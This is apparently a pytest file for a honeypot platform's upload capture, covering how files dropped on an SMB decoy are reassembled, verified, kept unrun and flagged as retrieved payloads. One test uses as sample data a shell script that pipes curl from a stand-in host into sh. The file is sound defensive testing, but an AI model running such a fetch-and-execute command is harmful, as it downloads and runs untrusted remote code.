"""Files written to an agent's SMB decoy under research capture (uploads.py): sent in parts, put together, checked,
kept unrun like a fetched payload, and raised as payload-retrieved on the source's incident."""
import base64
import gzip
import hashlib
import json
import uuid

import pytest
from django.db import transaction
from django.test import Client as HttpClient
from django.utils import timezone

from deceptionfield import capture, fetcher, services, uploads
from deceptionfield.contracts import Detail
from deceptionfield.models import Finding, Observation, Payload, Revision, Sensor, UploadPart

pytestmark = pytest.mark.django_db
MANIFEST = {"listeners": [{"id": "smb", "protocol": "smb", "port": 445}], "placements": []}
PE = b"MZ\x90\x00" + bytes(range(256)) * 1200  # 307 KB: two parts.


def smb_session(sensor):
    revision = Revision.objects.create(sensor=sensor, digest=uuid.uuid4().hex * 2, manifest=MANIFEST, actor="t")
    detail = Detail.model_validate(capture.stream(b"\xfeSMB" * 4, 16, 0.5))  # decoy-service-data
    obs = Observation(event_id=uuid.uuid4(), sensor=sensor, revision=revision, observed=timezone.now(),
                      audience="restricted", listener="smb", peer="203.0.113.7", action="connect",
                      outcome="accepted", detail=services.stored_detail(sensor, detail))
    with transaction.atomic():
        return services.admit(sensor, {obs.event_id: obs})[0]


def research(name="ws-17", site="a1"):
    return Sensor.objects.create(site_id=site, name=name, credential=name.ljust(64, "x"), capture="research",
                                 group="agent")


def parts(data, size=uploads.PART_MAX):
    chunks = [data[i:i + size] for i in range(0, len(data), size)] or [b""]
    return [gzip.compress(chunk) for chunk in chunks]


def send(sensor, event, data, name="drop\\invoice.exe", only=None):
    sha = hashlib.sha256(data).hexdigest()
    pieces = parts(data)
    states = []
    for index, piece in enumerate(pieces):
        if only is not None and index not in only:
            continue
        states.append(uploads.receive(sensor, event, "backups", name, sha, len(data), index, len(pieces), piece))
    return states


def test_a_file_in_parts_is_kept_and_raises_payload_retrieved_on_the_same_incident(tenants, settings, tmp_path):
    settings.SAMPLES_DIR = tmp_path / "samples"
    sensor = research()
    source = smb_session(sensor)
    assert send(sensor, source.event_id, PE) == ["partial", "stored"]
    assert not UploadPart.objects.exists()
    payload = Payload.objects.get()
    assert (payload.kind, payload.size, payload.sha256) == ("pe", len(PE), hashlib.sha256(PE).hexdigest())
    assert gzip.decompress(fetcher.sample_path(payload.sha256).read_bytes()) == PE
    finding = Finding.objects.get(rule="payload-retrieved")
    assert finding.incident_id == Finding.objects.get(evidence=source).incident_id
    upload = Observation.objects.get(provenance="upload")
    assert (upload.action, upload.outcome, upload.peer) == ("upload", "retrieved", "203.0.113.7")
    http = HttpClient()
    http.force_login(tenants.users["boss"])
    body = http.get(f"/api/v1/findings/{finding.pk}/evidence").json()
    assert body["payload"]["uploaded"] == "backups\\drop\\invoice.exe" and body["payload"]["url"] == ""
    assert send(sensor, source.event_id, PE) == ["known", "known"]  # Sent again: nothing new.
    assert Observation.objects.filter(provenance="upload").count() == 1


def test_parts_that_do_not_make_the_file_are_refused(tenants, settings, tmp_path):
    settings.SAMPLES_DIR = tmp_path / "samples"
    sensor = research()
    source = smb_session(sensor)
    sha = hashlib.sha256(PE).hexdigest()
    pieces = parts(PE)
    with pytest.raises(ValueError):  # A part of the wrong length.
        uploads.receive(sensor, source.event_id, "s", "f", sha, len(PE), 0, 2, gzip.compress(b"short"))
    with pytest.raises(ValueError):  # Parts that do not match the size.
        uploads.receive(sensor, source.event_id, "s", "f", sha, len(PE), 0, 5, pieces[0])
    with pytest.raises(ValueError):  # Not gzip.
        uploads.receive(sensor, source.event_id, "s", "f", sha, len(PE), 0, 2, b"plain")
    other = hashlib.sha256(b"other").hexdigest()
    uploads.receive(sensor, source.event_id, "s", "f", other, len(PE), 0, 2, pieces[0])
    with pytest.raises(ValueError):  # Whole, but not the file its hash says.
        uploads.receive(sensor, source.event_id, "s", "f", other, len(PE), 1, 2, pieces[1])
    assert not Payload.objects.exists() and not UploadPart.objects.exists()


def test_only_research_sensors_and_known_events(tenants, settings, tmp_path):
    settings.SAMPLES_DIR = tmp_path / "samples"
    sensor = research()
    source = smb_session(sensor)
    with pytest.raises(uploads.Missing):
        send(sensor, uuid.uuid4(), b"x")
    Sensor.objects.filter(pk=sensor.pk).update(capture="standard")
    with pytest.raises(uploads.Off):
        send(Sensor.objects.get(pk=sensor.pk), source.event_id, b"x")


def test_a_sensors_files_per_day_are_bounded(tenants, settings, tmp_path, monkeypatch):
    settings.SAMPLES_DIR = tmp_path / "samples"
    monkeypatch.setattr(uploads, "DAILY_FILES", 1)
    sensor = research()
    source = smb_session(sensor)
    assert send(sensor, source.event_id, b"first", name="a") == ["stored"]
    with pytest.raises(uploads.OverQuota):
        send(sensor, source.event_id, b"second", name="b")


def test_parts_of_a_file_that_never_completed_are_purged(tenants, settings, tmp_path):
    from datetime import timedelta
    settings.SAMPLES_DIR = tmp_path / "samples"
    sensor = research()
    source = smb_session(sensor)
    send(sensor, source.event_id, PE, only={0})
    uploads.purge(timezone.now() + timedelta(days=2))
    assert not UploadPart.objects.exists()


def test_the_wire_route(site_with_sensor, settings, tmp_path):
    settings.SAMPLES_DIR = tmp_path / "samples"
    site, sensor, token = site_with_sensor
    Sensor.objects.filter(pk=sensor.pk).update(capture="research")
    source = smb_session(Sensor.objects.get(pk=sensor.pk))
    data = b"#!/bin/sh\ncurl http://198.51.100.9/x | sh\n"

    def post(event, index=0, body=None):
        part = body or {"event": str(event), "share": "backups", "name": "x.sh",
                        "sha256": hashlib.sha256(data).hexdigest(), "size": len(data), "index": index, "parts": 1,
                        "data": base64.b64encode(gzip.compress(data)).decode()}
        return HttpClient().post("/wire/uploads/", json.dumps(part), content_type="application/json",
                                 HTTP_AUTHORIZATION=f"Bearer {token}")
    assert post(uuid.uuid4()).status_code == 404
    first = post(source.event_id)
    assert first.status_code == 201 and first.json() == {"stored": True, "state": "stored"}
    assert post(source.event_id).status_code == 200
    assert post(source.event_id, index=7).status_code == 422
    sync = HttpClient().post("/wire/sync/", json.dumps({"contract": 1, "backlog": 0, "stored": None, "ack": None,
                                                         "loss": None, "listeners": {}, "reached": {}}),
                             content_type="application/json", HTTP_AUTHORIZATION=f"Bearer {token}")
    assert sync.json()["uploads"] is True
